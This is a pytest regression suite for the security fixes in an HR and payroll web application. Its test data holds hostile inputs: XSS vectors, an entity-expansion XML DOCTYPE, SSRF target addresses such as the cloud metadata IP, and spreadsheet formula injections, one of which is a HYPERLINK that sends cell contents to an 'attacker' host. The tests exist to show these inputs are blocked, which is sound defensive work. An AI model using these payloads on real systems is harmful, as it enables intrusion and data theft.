"""Regression tests for the security assessment report of 22 Nov 2026 (docs/18-security-review.md, third pass). One block per finding, numbered as in the report.

Findings 7 (device key) is tested in test_biometric.py and test_security.py; 14 to 16 are front-end and build findings (type check, docs)."""

import importlib.util
import io
import json
import zipfile
from pathlib import Path

import openpyxl
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select

from app.core.config import get_settings
from app.core.security import hash_password, verify_password
from app.main import app
from app.models import Employee, EmployeeSalary, ListRecord, User
from app.services import bank_advice, safe_html, safe_zip, zk_device
from tests.conftest import PASSWORD
from tests.test_gateway import Page

API = "/api/v1"
PROFILE = f"{API}/requests/employee-profile-request"
INFO = f"{API}/requests/employee-info-request"
APP = {"X-Requested-With": "InovioHCM"}  # the header the web app sends with every call


def new_hire(**extra):
    return {"code": "", "name": "New Person", "username": "new.person@example.com", "account_status": "Active", "role_name": "User", "designation": "Clerk", **extra}


# ---- 1. an approval request cannot carry a login, a role or account changes -------------------------------------------------------------------------------------------


def test_a_profile_request_cannot_carry_an_administrator_role_or_a_password(client, auth, db, people):
    staff = auth("employee")
    for role in ("SystemAdmin", "System Administrator(Full Access)", "HR Manager(Limited Access)", "Complete but no Organization Edit rights"):
        refused = client.post(PROFILE, json={"data": {"payload": new_hire(role_name=role, login_password="Attack3r!pass")}}, headers=staff)
        assert refused.status_code == 422 and "Role Template" in refused.json()["detail"], role
    filed = client.post(PROFILE, json={"data": {"payloadChecked": True, "snap": {"role": "User (really)"}, "payload": new_hire(login_password="Attack3r!pass", profile={"_salary": {"monthly": "900000", "payroll": "Main"}, "_watch": "Blacklist", "City": "Lahore"})}}, headers=staff)
    assert filed.status_code == 201, filed.text
    stored = db.scalar(select(ListRecord).where(ListRecord.screen == "req:employee-profile-request")).cells[0]
    assert "login_password" not in stored["payload"] and "Attack3r!pass" not in json.dumps(stored)  # the password never reaches the database
    assert stored["payload"]["profile"] == {"City": "Lahore"}  # no salary from a login without write:payroll, no watch-list flag
    assert stored["snap"]["role"] == "User" and stored["snap"]["username"] == "new.person@example.com"  # what the approver reads comes from the payload, not from the requester's text

    # The approver's browser sends the payload it was given to the employee API: the new login is an ordinary one and the attacker's password does not open it.
    hr = auth("super_admin")
    row = client.get(PROFILE, headers=hr).json()["items"][0]
    assert client.post(f"{API}/employees", json=row["data"]["payload"], headers=hr).status_code == 201
    made = db.scalar(select(User).where(User.email == "new.person@example.com"))
    assert made is None or (made.role == "employee" and not verify_password("Attack3r!pass", made.password_hash))
    assert client.post(f"{API}/auth/login", json={"email": "new.person@example.com", "password": "Attack3r!pass"}).status_code == 401


def test_somebody_who_manages_roles_may_still_ask_for_a_template_they_hold(client, auth, people):
    assert client.post(PROFILE, json={"data": {"payload": new_hire(role_name="HR Manager(Limited Access)")}}, headers=auth("super_admin")).status_code == 201
    assert client.post(PROFILE, json={"data": {"payload": new_hire(role_name="SystemAdmin")}}, headers=auth("hr_admin")).status_code == 422  # HR does not manage roles


def test_an_info_request_changes_ordinary_fields_only_and_its_summary_is_written_by_the_server(client, auth, db, people):
    staff, me = auth("employee"), people["staff"].id
    for changes in ({"role_name": "SystemAdmin"}, {"account_status": "Active"}, {"username": "ceo@example.com"}, {"login_password": "Attack3r!pass"}, {"is_deleted": False}):
        refused = client.post(INFO, json={"data": {"employeeId": me, "payload": {"changes": changes, "profile": {}}}}, headers=staff)
        assert refused.status_code == 422, changes
    for profile in ({"_salary": {"monthly": "900000"}}, {"_watch": "Whitelist"}, {"_assets": []}):
        assert client.post(INFO, json={"data": {"employeeId": me, "payload": {"changes": {}, "profile": profile}}}, headers=staff).status_code == 422, profile
    body = {"data": {"employeeId": me, "values": {"city": "nothing to see"}, "payload": {"changes": {"city": "Karachi", "designation": "Director"}, "profile": {"MobileNo": "0300-1234567"}}}}
    filed = client.post(INFO, json=body, headers=staff)
    assert filed.status_code == 201, filed.text
    assert filed.json()["data"]["values"] == {"city": "-- -> Karachi", "designation": "-- -> Director", "Mobile No": "-- -> 0300-1234567"}  # every change is on the approver's screen
    assert filed.json()["data"]["payload"] == {"changes": {"city": "Karachi", "designation": "Director"}, "profile": {"MobileNo": "0300-1234567"}}
    edited = client.put(f"{INFO}/{filed.json()['id']}", json={"data": {"values": {"city": "harmless"}}}, headers=staff)
    assert edited.status_code == 409  # the summary cannot be rewritten after filing
    assert client.post(INFO, json={"data": {"employeeId": people["other"].id, "payload": {"changes": {"city": "X"}}}}, headers=staff).status_code == 403  # only for oneself


def test_a_payload_is_dropped_on_other_screens_and_a_request_filed_before_the_rules_is_cleaned_when_read(client, auth, db, people):
    staff = auth("employee")
    other = client.post(f"{API}/requests/suggestions", json={"data": {"values": {"Text": "hello"}, "payload": {"role_name": "SystemAdmin"}}}, headers=staff)
    assert other.status_code == 201 and "payload" not in other.json()["data"]
    old_profile = {"requesterId": 999, "status": "Pending", "addedOn": "", "addedBy": "x", "approvals": [], "payload": new_hire(role_name="SystemAdmin", login_password="Attack3r!pass", profile={"_salary": {"monthly": "1"}})}
    old_info = {"requesterId": 999, "employeeId": people["staff"].id, "status": "Pending", "addedOn": "", "addedBy": "x", "approvals": [], "values": {},
                "payload": {"changes": {"role_name": "SystemAdmin", "username": "ceo@example.com", "city": "Karachi"}, "profile": {"_salary": {"monthly": "1"}, "City": "Karachi"}}}
    db.add_all([ListRecord(screen="req:employee-profile-request", cells=[old_profile], status="Pending"), ListRecord(screen="req:employee-info-request", cells=[old_info], status="Pending")])
    db.commit()
    hr = auth("super_admin")
    seen = client.get(PROFILE, headers=hr).json()["items"][0]["data"]["payload"]
    assert "login_password" not in seen and seen["role_name"] == "User" and seen["profile"] == {}
    seen = client.get(INFO, headers=hr).json()["items"][0]["data"]["payload"]
    assert seen == {"changes": {"city": "Karachi"}, "profile": {"City": "Karachi"}}


# ---- 2. pay and exits are filed by the people responsible for them, within sane amounts ------------------------------------------------------------------------------


def test_an_employee_cannot_file_a_salary_change_or_their_own_exit(client, auth, db, people):
    staff, me = auth("employee"), people["staff"].id
    db.add(EmployeeSalary(employee_id=me, payroll_setup="Main", monthly_gross=50000, details={}))
    db.commit()
    raise_ = {"data": {"employeeId": me, "values": {"AmountType": "Incremented", "Amount": "999999999", "EffectiveDate": "2026-01-01"}}}
    assert client.post(f"{API}/requests/salary-changes", json=raise_, headers=staff).status_code == 403
    exit_ = {"data": {"employeeId": me, "values": {"ExitType": "Resignation", "LeavingDate": "2026-03-16", "IsClearance": "No", "ExitInterview": "No"}}}
    assert client.post(f"{API}/requests/employee-exit", json=exit_, headers=staff).status_code == 403
    db.expire_all()
    assert db.get(Employee, me).account_status == "Active" and db.scalar(select(EmployeeSalary).where(EmployeeSalary.employee_id == me)).monthly_gross == 50000
    assert client.post(f"{API}/requests/employee-exit", json=exit_, headers=auth("hr_admin")).status_code == 201  # HR files the exit


def test_a_payroll_request_has_an_upper_limit(client, auth, people):
    hr, other = auth("hr_admin"), people["other"].id
    for screen, key in (("bonus", "Amount"), ("salary-changes", "Amount"), ("allowance", "Amount"), ("loan-request", "LoanAmount")):
        answer = client.post(f"{API}/requests/{screen}", json={"data": {"employeeId": other, "values": {key: "999999999", "AmountType": "Incremented"}}}, headers=hr)
        assert answer.status_code == 422 and "cannot be more than" in answer.json()["detail"], screen


# ---- 3. signing out ends the token ----------------------------------------------------------------------------------------------------------------------------------------


def login(client, role="employee"):
    return {"Authorization": f"Bearer {client.post(f'{API}/auth/login', json={'email': f'{role}@example.com', 'password': PASSWORD}).json()['access_token']}"}


def test_a_token_stops_working_when_its_owner_signs_out(people):
    client = TestClient(app)
    first, second = login(client), login(client)  # the same login on two machines; one of the tokens was copied by somebody else
    assert client.get(f"{API}/auth/me", headers=first).status_code == 200
    assert client.post(f"{API}/auth/logout", headers=first).status_code == 200
    client.cookies.clear()
    assert client.get(f"{API}/auth/me", headers=first).status_code == 401  # replaying the token after Sign Out
    assert client.get(f"{API}/auth/me", headers=second).status_code == 401  # and every other token issued before it
    assert client.post(f"{API}/auth/refresh", json={}, headers=second).status_code == 401
    assert client.get(f"{API}/auth/me", headers=login(client)).status_code == 200  # a new sign-in works


def test_a_deactivated_login_does_not_come_back_with_its_old_token(client, auth, db, people):
    token, admin = auth("employee"), auth("super_admin")
    target = people["users"]["employee"].id
    assert client.patch(f"{API}/users/{target}", json={"is_active": False}, headers=admin).status_code == 200
    assert client.patch(f"{API}/users/{target}", json={"is_active": True}, headers=admin).status_code == 200
    assert client.get(f"{API}/auth/me", headers=token).status_code == 401
    assert client.get(f"{API}/auth/me", headers=auth("employee")).status_code == 200


# ---- 4. the browser's session is an HttpOnly cookie ----------------------------------------------------------------------------------------------------------------------


def test_sign_in_sets_an_http_only_same_site_cookie_that_only_the_application_page_can_use(people):
    client = TestClient(app)
    answer = client.post(f"{API}/auth/login", json={"email": "employee@example.com", "password": PASSWORD, "remember": True})
    cookie = answer.headers["set-cookie"].lower()
    assert "inoviohcm_session=" in cookie and "httponly" in cookie and "samesite=strict" in cookie and "path=/api" in cookie and "max-age=" in cookie
    assert client.get(f"{API}/auth/me").status_code == 401  # the cookie alone (a link or form on another site) is not a sign-in
    assert client.get(f"{API}/auth/me", headers=APP).json()["email"] == "employee@example.com"
    assert client.get(f"{API}/auth/me", headers={**APP, "Origin": "https://evil.example"}).status_code == 401  # nor a script running on another site
    assert client.get(f"{API}/auth/me", headers={**APP, "Origin": get_settings().cors_list[0]}).status_code == 200
    # a save from the page's own address (a browser names its Origin on every POST): opened by an IP or a domain that is not in CORS_ORIGINS, directly or behind a proxy that rewrites Host
    assert client.post(f"{API}/auth/refresh", json={"remember": True}, headers={**APP, "Origin": "http://testserver"}).status_code == 200
    proxied = {**APP, "Origin": "http://192.168.1.20:5173", "X-Forwarded-Host": "192.168.1.20:5173"}
    assert client.post(f"{API}/auth/refresh", json={"remember": True}, headers=proxied).status_code == 200
    assert client.post(f"{API}/auth/refresh", json={"remember": True}, headers={**proxied, "Origin": "https://evil.example"}).status_code == 401
    refreshed = client.post(f"{API}/auth/refresh", json={"remember": False}, headers=APP)
    assert refreshed.status_code == 200 and "max-age" not in refreshed.headers["set-cookie"].lower()  # not remembered: gone when the browser closes
    out = client.post(f"{API}/auth/logout", headers=APP)
    assert out.status_code == 200 and 'inoviohcm_session=""' in out.headers["set-cookie"]  # Sign Out clears it
    assert client.get(f"{API}/auth/me", headers=APP).status_code == 401


def test_the_cookie_is_marked_secure_in_production_and_over_https(people, monkeypatch):
    plain = TestClient(app).post(f"{API}/auth/login", json={"email": "employee@example.com", "password": PASSWORD})
    assert "secure" not in plain.headers["set-cookie"].lower()  # development over http: a Secure cookie would never come back
    https = TestClient(app, base_url="https://testserver").post(f"{API}/auth/login", json={"email": "employee@example.com", "password": PASSWORD})
    assert "secure" in https.headers["set-cookie"].lower()
    monkeypatch.setattr(get_settings(), "session_cookie_secure", True)
    assert "secure" in TestClient(app).post(f"{API}/auth/login", json={"email": "employee@example.com", "password": PASSWORD}).headers["set-cookie"].lower()


def test_the_session_cookie_works_through_the_encrypted_gateway(people):
    client = TestClient(app)
    page = Page(client)

    def call(method, path, body=None, headers=None):
        """Like Page.call, with the application's own header inside the envelope."""
        import os

        from cryptography.hazmat.primitives.ciphers.aead import AESGCM

        from app.api.v1.endpoints.gateway import b64, unb64

        plain = json.dumps({"m": method, "p": path, "h": headers or {}, "b": None if body is None else json.dumps(body), "f": None})
        iv = os.urandom(12)
        sent = client.post(f"{API}/g", json={"k": page.pub, "n": b64(iv), "d": b64(AESGCM(page.key).encrypt(iv, plain.encode(), None))})
        reply = sent.json()
        opened = json.loads(AESGCM(page.key).decrypt(unb64(reply["n"]), unb64(reply["d"]), None))
        return opened["s"], sent

    status, sent = call("POST", "/auth/login", {"email": "employee@example.com", "password": PASSWORD}, APP)
    assert status == 200 and "httponly" in sent.headers["set-cookie"].lower()  # the sign-in inside the envelope sets the browser's cookie
    assert call("GET", "/auth/me", headers=APP)[0] == 200  # and the next sealed call is signed in by it, with no token in the page
    assert call("GET", "/auth/me")[0] == 401  # without the application's header the cookie does not count
    assert call("POST", "/auth/logout", headers=APP)[0] == 200
    assert call("GET", "/auth/me", headers=APP)[0] == 401


# ---- 5. stored text never keeps HTML that can run -----------------------------------------------------------------------------------------------------------------------


def test_the_html_cleaner_keeps_formatting_and_drops_everything_that_runs():
    dirty = ('<p onclick="x()">Hello <b>team</b></p><script>alert(1)</script><img src=x onerror=alert(1)><svg onload=alert(1)><circle/></svg>'
             '<a href="javascript:alert(1)">bad</a><a href=" JaVaScRiPt:alert(1)">bad2</a><a href="https://example.com/a?b=1&c=2">good</a><iframe src="//evil"></iframe>'
             '<table><tr><td colspan="2" style="x">cell</td></tr></table><math><mi xlink:href="data:x">m</mi></math><x-unknown onfocus=alert(1) autofocus>text</x-unknown>')
    clean = safe_html.clean(dirty)
    assert clean == ('<p>Hello <b>team</b></p><a>bad</a><a>bad2</a><a href="https://example.com/a?b=1&amp;c=2" target="_blank" rel="noopener noreferrer">good</a>'
                     '<table><tr><td colspan="2">cell</td></tr></table>text')
    assert safe_html.clean(clean) == clean  # cleaning what is clean changes nothing
    for vector in ("<scr<script>ipt>alert(1)</scr</script>ipt>", "<img/src/onerror=alert(1)>", "<body onload=alert(1)>", "<a href='&#106;avascript:alert(1)'>x</a>", "<style>*{background:url(javascript:1)}</style>",
                   "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>", "<!--><script>alert(1)</script>-->", "<object data='javascript:alert(1)'>", "<form action=javascript:alert(1)><button>go"):
        out = safe_html.clean(vector).lower()
        assert "<script" not in out and "onerror" not in out and "onload" not in out and "javascript" not in out and "ontoggle" not in out and "onfocus" not in out and "<style" not in out, vector
    for plain in ("a < b and c > d", "Name <a@b.com>", "Dear {{name}}, pay is 5 < 6", "R&D <draft>", "", "2 << 3"):
        assert safe_html.clean(plain) == plain  # text that only looks a little like markup is not touched


def test_every_way_of_storing_a_row_cleans_it(client, auth, db, people):
    hr = auth("super_admin")
    made = client.post(f"{API}/records/catalog-designation", json={"cells": ["Engineer", '<p>Builds things</p><img src=x onerror="fetch(1)"><script>steal()</script>'], "status": "Active"}, headers=hr)
    assert made.status_code == 201 and made.json()["cells"] == ["Engineer", "<p>Builds things</p>"]
    changed = client.put(f"{API}/records/catalog-designation/{made.json()['id']}", json={"cells": ["Engineer", '<b onmouseover="x()">Bold</b>'], "status": "Active"}, headers=hr)
    assert changed.json()["cells"][1] == "<b>Bold</b>"
    row = ListRecord(screen="catalog-designation", cells=["Imported", "<iframe src=//evil></iframe><i>ok</i>"], status="Active")  # an import or a script writes the model directly
    db.add(row)
    db.commit()
    assert row.cells == ["Imported", "<i>ok</i>"]
    filed = client.post(f"{API}/requests/suggestions", json={"data": {"values": {"Text": "<script>x</script>Thanks <a@b.com>"}}}, headers=auth("employee"))
    assert filed.json()["data"]["values"]["Text"] == "Thanks "  # inside a request too (the unknown tag goes with the markup around it)


# ---- 6. wrong passwords lock the guesser's machine out, not the account's owner ------------------------------------------------------------------------------------------


def test_five_wrong_passwords_lock_out_that_machine_only(people):
    attacker, owner = TestClient(app, client=("203.0.113.9", 50000)), TestClient(app, client=("198.51.100.7", 50000))
    for _ in range(5):
        assert attacker.post(f"{API}/auth/login", json={"email": "super_admin@example.com", "password": "wrong"}).status_code == 401
    assert attacker.post(f"{API}/auth/login", json={"email": "super_admin@example.com", "password": PASSWORD}).status_code == 429  # the guesser waits
    assert owner.post(f"{API}/auth/login", json={"email": "super_admin@example.com", "password": PASSWORD}).status_code == 200  # the administrator is not locked out
    assert attacker.post(f"{API}/auth/login", json={"email": "hr_admin@example.com", "password": PASSWORD}).status_code == 200  # other accounts from that machine: the per-machine limit is 50


def test_the_sign_in_counters_cannot_grow_without_end(monkeypatch):
    from app.api.v1.endpoints import auth as auth_module

    monkeypatch.setattr(auth_module, "MAX_BUCKETS", 50)
    store: dict[str, list[float]] = {}
    for index in range(5000):
        auth_module._note(store, f"made-up-{index}@example.com|203.0.113.9", float(index), auth_module.WINDOW)
    assert len(store) <= 50 and "made-up-4999@example.com|203.0.113.9" in store  # the newest are kept, the oldest dropped


# ---- 8. the employee directory ----------------------------------------------------------------------------------------------------------------------------------------------


def test_a_line_manager_sees_the_team_without_birthdays_or_email_addresses(client, auth, db, people):
    staff, other = people["staff"], people["other"]
    staff.birthday, staff.username = "1990-05-01", "employee@example.com"
    other.birthday, other.anniversary, other.username, other.reports_to, other.cnic = "1985-02-03", "2015-06-07", "other@example.com", f"{staff.name} ({staff.code})", "35202-1234567-1"
    db.add(Employee(code="E-3", name="Stranger Person", birthday="1970-01-01", username="stranger@example.com"))
    db.commit()
    listed = {item["code"]: item for item in client.get(f"{API}/employees?size=200", headers=auth("employee")).json()["items"]}
    assert set(listed) == {"E-1", "E-2"}  # oneself and the people who report to one; never the whole company
    assert (listed["E-2"]["birthday"], listed["E-2"]["anniversary"], listed["E-2"]["username"], listed["E-2"]["cnic"]) == ("", "", "", "")
    assert listed["E-1"]["birthday"] == "1990-05-01" and listed["E-1"]["username"] == "employee@example.com"  # one's own record is one's own
    one = client.get(f"{API}/employees/{other.id}", headers=auth("employee")).json()
    assert one["birthday"] == "" and one["username"] == "" and one["profile"] is None
    hr = {item["code"]: item for item in client.get(f"{API}/employees?size=200", headers=auth("hr_admin")).json()["items"]}
    assert len(hr) == 3 and hr["E-2"]["birthday"] == "1985-02-03" and hr["E-2"]["username"] == "other@example.com"


# ---- 9 and 17. uploads are judged by what they are -----------------------------------------------------------------------------------------------------------------------


def workbook(rows) -> bytes:
    book = openpyxl.Workbook()
    for row in rows:
        book.active.append(row)
    out = io.BytesIO()
    book.save(out)
    return out.getvalue()


def with_part(content: bytes, name: str, change) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(content)) as source, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as target:
        for item in source.infolist():
            data = source.read(item.filename)
            target.writestr(item, change(data) if item.filename == name else data)
    return out.getvalue()


def test_a_workbook_with_a_doctype_or_entities_is_refused_before_it_is_parsed(client, auth, people):
    good = workbook([["EmployeeCode", "Amount"], ["E-1", 5]])
    staff = auth("employee")
    assert client.post(f"{API}/uploads/parse", files={"file": ("ok.xlsx", good)}, headers=staff).status_code == 200
    bomb = b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]>'
    for part in ("xl/workbook.xml", "xl/worksheets/sheet1.xml", "[Content_Types].xml"):
        bad = with_part(good, part, lambda data: bomb + data.split(b"?>", 1)[-1])  # the part's own XML declaration is replaced by one followed by a DOCTYPE
        answer = client.post(f"{API}/uploads/parse", files={"file": ("bomb.xlsx", bad)}, headers=staff)
        assert answer.status_code == 422 and "Excel does not write" in answer.json()["detail"], part
    with pytest.raises(safe_zip.UnsafeWorkbook):
        safe_zip.check_workbook(with_part(good, "xl/workbook.xml", lambda data: data.decode().encode("utf-16")))


def test_a_file_is_read_by_its_content_not_its_name(client, auth, people):
    staff, hr = auth("employee"), auth("hr_admin")
    good = workbook([["EmployeeCode", "Amount"], ["E-1", 5]])
    for name, content in (("page.xlsx", b"<html><script>alert(1)</script></html>"), ("tool.xlsx", b"MZ\x90\x00\x03\x00\x00\x00"), ("archive.xlsx", zip_of({"readme.txt": b"hi"})),
                          ("sheet.csv", good), ("binary.csv", b"\x00\x01\x02\x03binary")):
        answer = client.post(f"{API}/uploads/parse", files={"file": (name, content)}, headers=staff)
        assert answer.status_code == 422, name
    assert client.post(f"{API}/uploads/parse", files={"file": ("page.html", b"<html></html>")}, headers=staff).status_code == 422
    assert client.post(f"{API}/uploads/parse", files={"file": ("ok.csv", b"EmployeeCode,Amount\r\nE-1,5\r\n")}, headers=staff).json()["count"] == 1
    for name, content in (("log.exe", b"1,2026-03-02 09:00:00"), ("log.txt", b"MZ\x00\x00\x00"), ("log.dat", good)):
        assert client.post(f"{API}/attendance/device-punches/upload", files={"file": (name, content)}, headers=hr).status_code == 422, name


def zip_of(parts: dict[str, bytes]) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        for name, data in parts.items():
            archive.writestr(name, data)
    return out.getvalue()


# ---- 10. a device address is never the server or its neighbours' services -------------------------------------------------------------------------------------------------


def test_device_addresses_cannot_point_at_the_server_the_metadata_service_or_another_service(monkeypatch):
    for host in ("127.0.0.1", "localhost", "169.254.169.254", "169.254.1.1", "::1", "::ffff:169.254.169.254", "::ffff:127.0.0.1", "fe80::1", "0.0.0.0", "224.0.0.1", "10.100.3.255", "240.0.0.1"):
        with pytest.raises(zk_device.DeviceError):
            zk_device.check_address(host, 4370)
    assert zk_device.check_address("10.100.3.20", 4370) == "10.100.3.20"  # a device on the company network
    assert zk_device.check_address("113.203.239.254", 52561) == "113.203.239.254"  # the port its site forwards
    for host, port in (("10.100.3.20", 3306), ("10.100.3.20", 22), ("192.168.1.10", 8000), ("113.203.239.254", 22), ("113.203.239.254", 443), ("10.100.3.20", 0), ("10.100.3.20", 70000)):
        with pytest.raises(zk_device.DeviceError):
            zk_device.check_address(host, port)
    monkeypatch.setattr(get_settings(), "device_ports", "4370, 4371")
    assert zk_device.check_address("10.100.3.20", 4371)
    monkeypatch.setattr(get_settings(), "device_networks", "10.100.0.0/16, 113.203.239.254/32")
    assert zk_device.check_address("10.100.1.5", 4370) and zk_device.check_address("113.203.239.254", 52561)
    for host in ("10.200.1.5", "192.168.1.10", "8.8.8.8"):
        with pytest.raises(zk_device.DeviceError):
            zk_device.check_address(host, 4370)


def test_reading_a_device_checks_its_address_and_port_first(client, auth, db, people):
    hr = auth("hr_admin")
    for cells in (["169.254.169.254", "80", "MB360", "HO", "", ""], ["127.0.0.1", "3306", "MB360", "HO", "", ""], ["10.100.3.20", "3306", "MB360", "HO", "", ""]):
        row = ListRecord(screen="org-biometric-device", cells=cells, status="Active")
        db.add(row)
        db.commit()
        answer = client.post(f"{API}/attendance/devices/sync", json={"record_id": row.id}, headers=hr)
        assert answer.status_code == 502 and ("not a device" in answer.json()["detail"]), cells


# ---- 11. CSV files do not carry formulas -----------------------------------------------------------------------------------------------------------------------------------


def test_csv_cells_that_would_run_as_a_formula_are_written_as_text():
    assert safe_zip.csv_text('=HYPERLINK("http://attacker/?"&A1,"x")') == '\'=HYPERLINK("http://attacker/?"&A1,"x")'
    for risky in ("+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(1+1)", "\tx", "\r=1+1"):
        assert safe_zip.csv_text(risky) == "'" + risky
    for plain in ("Ali Khan", "-1,250.50", "-500", "+92300", "0012345678", "20261124-Payroll-001", "", "12%"):
        assert safe_zip.csv_text(plain) == plain
    assert safe_zip.csv_text(None) == "" and safe_zip.csv_text(12) == "12"
    row = {"company_account": "0012345678", "unique_id": "20261124-Payroll-001", "type": "IBFT", "sender": "INOVIOTECH PRIVATE LIMITED", "amount": "45000", "name": '=HYPERLINK("http://attacker","x")',
           "account": "+1234", "bank_code": "54", "bank": "@Habib", "remarks": "-Synexio Salary (Jan-26)"}
    lines = bank_advice.to_csv([row]).decode("utf-8-sig").splitlines()
    assert lines[1] == '0012345678,20261124-Payroll-001,IBFT,INOVIOTECH PRIVATE LIMITED,45000,"\'=HYPERLINK(""http://attacker"",""x"")",+1234,54,\'@Habib,,,\'-Synexio Salary (Jan-26),,,'


# ---- 12. what an installation shows and starts with ------------------------------------------------------------------------------------------------------------------------


def test_health_says_only_whether_the_application_works(client, monkeypatch):
    answer = client.get("/health")
    assert answer.status_code == 200 and answer.json() == {"status": "ok"}  # no product name, version or database detail

    def broken():
        raise RuntimeError("connection refused to 10.0.0.5:3306 as hcm_user")

    monkeypatch.setattr("app.main.get_engine", broken)
    down = client.get("/health")
    assert down.status_code == 503 and down.json() == {"status": "unavailable"}


def test_the_first_administrator_is_not_created_with_a_placeholder_or_weak_password(db, monkeypatch, capsys):
    spec = importlib.util.spec_from_file_location("seed_script", Path(__file__).resolve().parents[1] / "scripts" / "seed.py")
    seed = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(seed)
    for weak in ("replace_with_secure_password", "changeme", "123", "Passw0rd!x", "Admin12345678", "aaaaaaaaaaaa1", "muhammad.umair2026"):
        assert seed.weak_admin_password(weak, "muhammad.umair@inoviotech.com"), weak
    assert seed.weak_admin_password("T7#kLm9$qRz2vX", "muhammad.umair@inoviotech.com") == ""
    monkeypatch.setenv("SEED_ADMIN_EMAIL", "first@example.com")
    monkeypatch.setenv("SEED_ADMIN_PASSWORD", "replace_with_secure_password")
    seed.seed_admin(db)
    db.flush()
    assert db.scalar(select(User).where(User.email == "first@example.com")) is None and "no user created" in capsys.readouterr().out
    monkeypatch.setenv("SEED_ADMIN_PASSWORD", "T7#kLm9$qRz2vX")
    seed.seed_admin(db)
    db.flush()
    assert db.scalar(select(User).where(User.email == "first@example.com")).role == "super_admin"


def test_the_api_documentation_is_not_served_in_production(monkeypatch):
    from app.main import create_app

    monkeypatch.setattr(get_settings(), "app_env", "production")
    monkeypatch.setattr(get_settings(), "gateway_only", False)
    production = TestClient(create_app())
    assert production.get("/docs").status_code == 404 and production.get("/openapi.json").status_code == 404 and production.get("/redoc").status_code == 404


# ---- 13. lists are paged by the database --------------------------------------------------------------------------------------------------------------------------------------


def test_request_lists_page_in_the_database_and_show_each_login_only_its_own(client, auth, db, people):
    staff, hr = auth("employee"), auth("hr_admin")
    stranger = User(email="stranger@example.com", full_name="Stranger", password_hash=hash_password(PASSWORD), role="employee", employee_id=people["other"].id)
    db.add(stranger)
    db.commit()
    theirs = {"Authorization": f"Bearer {client.post(f'{API}/auth/login', json={'email': 'stranger@example.com', 'password': PASSWORD}).json()['access_token']}"}
    for index in range(3):
        assert client.post(f"{API}/requests/suggestions", json={"data": {"values": {"Text": f"mine {index}"}}}, headers=staff).status_code == 201
    for index in range(2):
        assert client.post(f"{API}/requests/suggestions", json={"data": {"values": {"Text": f"theirs {index}"}}}, headers=theirs).status_code == 201
    mine = client.get(f"{API}/requests/suggestions?size=2&page=2", headers=staff).json()
    assert mine["total"] == 3 and [item["data"]["values"]["Text"] for item in mine["items"]] == ["mine 0"]
    assert client.get(f"{API}/requests/suggestions", headers=theirs).json()["total"] == 2
    everything = client.get(f"{API}/requests/suggestions?size=2&page=3", headers=hr).json()
    assert everything["total"] == 5 and len(everything["items"]) == 1
    assert client.get(f"{API}/requests/suggestions?size=2&page=1&state=Approved", headers=hr).json()["total"] == 0


def test_an_approver_still_sees_the_requests_routed_to_them(client, auth, db, people):
    """The SQL narrowing of the list must not lose a request whose route names the login's employee (the manager of the requester)."""
    boss = Employee(code="B-1", name="Boss Person")
    db.add(boss)
    db.flush()
    people["staff"].reports_to = "Boss Person (B-1)"
    db.add(User(email="boss@example.com", full_name="Boss Person", password_hash=hash_password(PASSWORD), role="employee", employee_id=boss.id))
    db.commit()
    filed = client.post(f"{API}/requests/shift-request", json={"data": {"employeeId": people["staff"].id, "values": {"Reason": "x"}}}, headers=auth("employee"))
    assert filed.status_code == 201 and filed.json()["data"]["route"][0]["employeeId"] == boss.id
    theirs = {"Authorization": f"Bearer {client.post(f'{API}/auth/login', json={'email': 'boss@example.com', 'password': PASSWORD}).json()['access_token']}"}
    listed = client.get(f"{API}/requests/shift-request", headers=theirs).json()
    assert listed["total"] == 1 and listed["items"][0]["awaiting_me"] is True


def test_what_the_web_app_does_with_its_cookie_session_still_reaches_system_logs(people, db):
    from app.models import SystemLog

    client = TestClient(app)
    assert client.post(f"{API}/auth/login", json={"email": "hr_admin@example.com", "password": PASSWORD}).status_code == 200
    assert client.post(f"{API}/departments", json={"name": "Legal", "code": "L1"}, headers=APP).status_code == 201  # no Authorization header: the cookie signs the call
    db.expire_all()
    made = [(line.action, line.detail) for line in db.scalars(select(SystemLog).where(SystemLog.user_name == "Hr Admin")) if line.log_type != "LoginLogout"]
    assert made == [("Create", "POST /departments")]
